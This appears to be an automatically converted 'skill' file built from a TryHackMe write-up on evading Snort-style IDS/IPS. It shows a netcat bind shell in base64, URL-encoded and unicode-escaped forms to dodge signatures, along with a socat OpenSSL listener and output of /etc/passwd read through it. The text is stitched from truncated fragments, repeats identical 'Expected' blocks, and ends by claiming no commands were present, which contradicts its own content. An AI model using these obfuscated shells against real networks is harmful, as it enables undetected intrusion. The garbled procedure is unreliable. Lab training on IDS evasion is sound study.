---
id: challenge-network-security-solutions-88dc24
name: Network Security Solutions
description: An Intrusion Detection System (IDS) is a system that detects network or system intrusions. One analogy that comes to mind is a guard watching live feeds from different security cameras. He can spot a theft, but he cannot stop it by himself. However, if this guard can contact another guard and ask them to stop the robber, detection turns into prevention. An Intrusion Detection and Prevention System (IDPS) or simply Intrusion Prevention System (IPS) is a system that can detect and prevent intrusions. Understanding the difference between detection and prevention is essential. Snort is a network i
category: web
triggers: [network security solutions, general, unknown, network, security, solutions]
tools: [nmap, netcat, socat, file, wireshark, openssl, cyberchef]
artifacts: [.txt]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-tryhackme-and-hackthebox-d94b5661a43c
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Network Security Solutions

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-tryhackme-and-hackthebox-d94b5661a43c.json` (`TECH-ECAFF5AED060F443`)
**Source validation:** `imported`

## When to use

- Network Security Solutions
- general
- Unknown

## Steps

### 1. IDS/IPS Rule Triggering

Each IDS/IPS has a certain syntax to write its rules. For example, Snort uses the following format for its rules: Rule Header (Rule Options), where Rule Header constitutes: Action: Examples of action include alert, log, pass, drop, and reject. Protocol: TCP, UDP, ICMP, or IP. Source IP/Source Port: !{target_ip}/16 any refers to everything not in the class B subnet {target_ip}/16. Direction of Flow: -> indicates left (source) to right (destination), while <> indicates bi-directional traffic. Destinat

**Expected:** Snort Logs [**] [1:1000031:1] Netcat Exploitation [**] [Priority: 0] 01/14-12:51:26.717401 {target_ip}:45480 -> {target_ip}:80 TCP TTL:63 TOS:0x0 ID:34278 IpLen:20 DgmLen:541 DF ***AP*** Seq: 0x26B5C2F Ack: 0x0 Win: 0x0 TcpLen: 32 [**] [1:1000031:1] Netcat Exploitation [**] [Priority: 0] 01/14-12:51:26.717401 {target_ip}:45480 -> {target_ip}:80 TCP TTL:63 TOS:0x0 ID:34278 IpLen:20 DgmLen:541 DF ***AP*** Seq: 0x26B5C2F Ack: 0xF1090882 Win: 0x3F TcpLen: 32 TCP Options (3) => NOP NOP TS: 2244530364

### 2. Evasion via Protocol Manipulation

Evading a signature-based IDS/IPS requires that you manipulate your traffic so that it does not match any IDS/IPS signatures. Here are four general approaches you might consider to evade IDS/IPS systems. Evasion via Protocol Manipulation Evasion via Payload Manipulation Evasion via Route Manipulation Evasion via Tactical Denial of Service (DoS) This room focuses on evasion using nmap and ncat/socat. The evasion techniques related to Nmap are discussed in great detail in the Firewalls room. This

**Expected:** ┌──(kali㉿kali)-[~] └─$ sudo nmap -sF -Pn {target_ip} [sudo] password for kali: Starting Nmap 7.92 ( https://nmap.org ) at 2022-09-11 11:20 EDT Nmap scan report for {target_ip} Host is up (0.19s latency). Not shown: 998 closed tcp ports (reset) PORT STATE SERVICE 22/tcp open|filtered ssh 8080/tcp open|filtered http-proxy Nmap done: 1 IP address (1 host up) scanned in 9.40 seconds

### 3. Evasion via Payload Manipulation

Evasion via payload manipulation includes: Obfuscating and encoding the payload Encrypting the communication channel Modifying the shellcode Obfuscate and Encode the Payload Because the IDS rules are very specific, you can make minor changes to avoid detection. The changes include adding extra bytes, obfuscating the attack data, and encrypting the communication. Consider the command ncat -lvnp 1234 -e /bin/bash, where ncat will listen on TCP port 1234 and connect any incoming connection to the B Documented artifact: pentester@TryHackMe$ cat input.txt ncat -lvnp 1234 -e /bin/bash $ base64 input.txt bmNhdCAtbHZucCAxMjM0IC1lIC9iaW4vYmFzaA==

**Expected:** pentester@TryHackMe$ socat -d -d OPENSSL-LISTEN:4443,cert=thm-reverse.pem,verify=0,fork STDOUT [...] 2022/02/24 15:54:28 socat[7620] N starting data transfer loop with FDs [7,7] and [1,1] cat /etc/passwd root:x:0:0:root:/root:/bin/bash bin:x:1:1:bin:/bin:/sbin/nologin [...] ... ┌──(kali㉿kali)-[~/IDS_IPS_evasion] └─$ nano input.txt ┌──(kali㉿kali)-[~/IDS_IPS_evasion] └─$ base64 input.txt bmNhdCAtbHZucCAxMjM0IC1lIC9iaW4vYmFzaAo= ┌──(kali㉿kali)-[~/IDS_IPS_evasion] └─$ openssl req -x509 -newkey rsa:4

### 4. Evasion via Payload Manipulation (command 2)

Evasion via payload manipulation includes: Obfuscating and encoding the payload Encrypting the communication channel Modifying the shellcode Obfuscate and Encode the Payload Because the IDS rules are very specific, you can make minor changes to avoid detection. The changes include adding extra bytes, obfuscating the attack data, and encrypting the communication. Consider the command ncat -lvnp 1234 -e /bin/bash, where ncat will listen on TCP port 1234 and connect any incoming connection to the B Documented artifact: Pentester Terminal pentester@TryHackMe$ urlencode ncat -lvnp 1234 -e /bin/bash ncat%20-lvnp%201234%20-e%20%2Fbin%2Fbash

**Expected:** pentester@TryHackMe$ socat -d -d OPENSSL-LISTEN:4443,cert=thm-reverse.pem,verify=0,fork STDOUT [...] 2022/02/24 15:54:28 socat[7620] N starting data transfer loop with FDs [7,7] and [1,1] cat /etc/passwd root:x:0:0:root:/root:/bin/bash bin:x:1:1:bin:/bin:/sbin/nologin [...] ... ┌──(kali㉿kali)-[~/IDS_IPS_evasion] └─$ nano input.txt ┌──(kali㉿kali)-[~/IDS_IPS_evasion] └─$ base64 input.txt bmNhdCAtbHZucCAxMjM0IC1lIC9iaW4vYmFzaAo= ┌──(kali㉿kali)-[~/IDS_IPS_evasion] └─$ openssl req -x509 -newkey rsa:4

### 5. Evasion via Payload Manipulation (command 3)

Evasion via payload manipulation includes: Obfuscating and encoding the payload Encrypting the communication channel Modifying the shellcode Obfuscate and Encode the Payload Because the IDS rules are very specific, you can make minor changes to avoid detection. The changes include adding extra bytes, obfuscating the attack data, and encrypting the communication. Consider the command ncat -lvnp 1234 -e /bin/bash, where ncat will listen on TCP port 1234 and connect any incoming connection to the B Documented artifact: input ncat -lvnp 1234 -e /bin/bash recipe: escape unicode characters output \u006E\u0063\u0061\u0074\u0020\u002D\u006C\u0076\u006E\u0070\u0020\u0031\u0032\u0033\u0034\u0020\u002D\u0065\u0020\u002F\u0062\u0069\u006E\u002F\u0062\u0061\u0073\u0068

**Expected:** pentester@TryHackMe$ socat -d -d OPENSSL-LISTEN:4443,cert=thm-reverse.pem,verify=0,fork STDOUT [...] 2022/02/24 15:54:28 socat[7620] N starting data transfer loop with FDs [7,7] and [1,1] cat /etc/passwd root:x:0:0:root:/root:/bin/bash bin:x:1:1:bin:/bin:/sbin/nologin [...] ... ┌──(kali㉿kali)-[~/IDS_IPS_evasion] └─$ nano input.txt ┌──(kali㉿kali)-[~/IDS_IPS_evasion] └─$ base64 input.txt bmNhdCAtbHZucCAxMjM0IC1lIC9iaW4vYmFzaAo= ┌──(kali㉿kali)-[~/IDS_IPS_evasion] └─$ openssl req -x509 -newkey rsa:4

_No executable command or code block was present in the source._

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
